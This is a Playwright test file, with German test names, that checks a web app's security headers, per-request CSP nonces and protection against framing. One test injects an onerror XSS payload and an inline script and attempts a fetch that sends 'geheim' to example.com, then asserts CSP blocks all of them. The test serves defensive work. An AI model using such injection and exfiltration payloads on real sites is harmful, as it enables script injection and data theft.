import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { expect } from "@playwright/test";
import { signIn, test } from "./test";

test("jede Antwort bekommt die Security-Header, auch Fehler und gebaute Dateien", async ({
  page,
}) => {
  const login = await page.request.get("/login");
  const file = /\/_next\/static\/[^"]+\.js/.exec(await login.text())![0];
  for (const path of ["/login", "/", "/gibt-es-nicht", "/api/neu", file]) {
    const response = await page.request.get(path, { maxRedirects: 0 });
    const headers = response.headers();
    expect.soft(headers["x-content-type-options"], path).toBe("nosniff");
    // Die Policy gehört zur Seite, eine Datei hat keine.
    if (path !== file)
      expect
        .soft(headers["content-security-policy"], path)
        .toContain("frame-ancestors 'none'");
  }
});

test("jede Anfrage bekommt einen neuen Nonce, und jedes Skript im HTML trägt ihn", async ({
  page,
}) => {
  await signIn(page);
  const seen = new Set<string>();
  for (const path of ["/", "/", "/gibt-es-nicht"]) {
    const response = await page.request.get(path);
    const policy = response.headers()["content-security-policy"]!;
    const nonce = /'nonce-([^']+)'/.exec(policy)![1]!;
    seen.add(nonce);
    const scripts = (await response.text()).match(/<script\b[^>]*>/g)!;
    expect(scripts.length).toBeGreaterThan(5);
    for (const script of scripts)
      expect.soft(script).toContain(`nonce="${nonce}"`);
    expect.soft(policy).not.toMatch(/script-src[^;]*unsafe/);
  }
  expect(seen.size).toBe(3);
});

test("eingeschleustes Skript läuft nicht und schickt nichts nach draußen", async ({
  page,
  blocked,
}) => {
  await signIn(page);
  const result = await page.evaluate(async () => {
    const attack = document.createElement("div");
    attack.innerHTML = `<img src="/x" onerror="window.hacked = 'onerror'">`;
    const inline = document.createElement("script");
    inline.textContent = "window.hacked = 'inline'";
    document.body.append(attack, inline);
    const sent = await fetch("https://example.com/?q=geheim").then(
      () => true,
      () => false,
    );
    await new Promise((resolve) => setTimeout(resolve, 500));
    return { hacked: "hacked" in window, sent };
  });
  expect(result).toEqual({ hacked: false, sent: false });
  // Hier ist das Aufhalten der Zweck.
  const reasons = blocked.splice(0).join("\n");
  expect(reasons).toContain("inline event handler");
  expect(reasons).toContain("inline script");
  expect(reasons).toContain("connect-src");
});

test("eine fremde Seite kann die App nicht einbetten", async ({
  page,
  blocked,
  baseURL,
}) => {
  const other = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html" });
    response.end(`<iframe src="${baseURL}/login"></iframe>`);
  });
  await new Promise<void>((done) => other.listen(0, done));
  try {
    const { port } = other.address() as AddressInfo;
    await page.goto(`http://localhost:${port}`);
    await expect.poll(() => blocked.length).toBe(1);
    await expect(page.frameLocator("iframe").getByLabel("E-Mail")).toHaveCount(
      0,
    );
  } finally {
    other.close();
  }
  expect(blocked.splice(0)[0]).toContain("frame-ancestors");
});
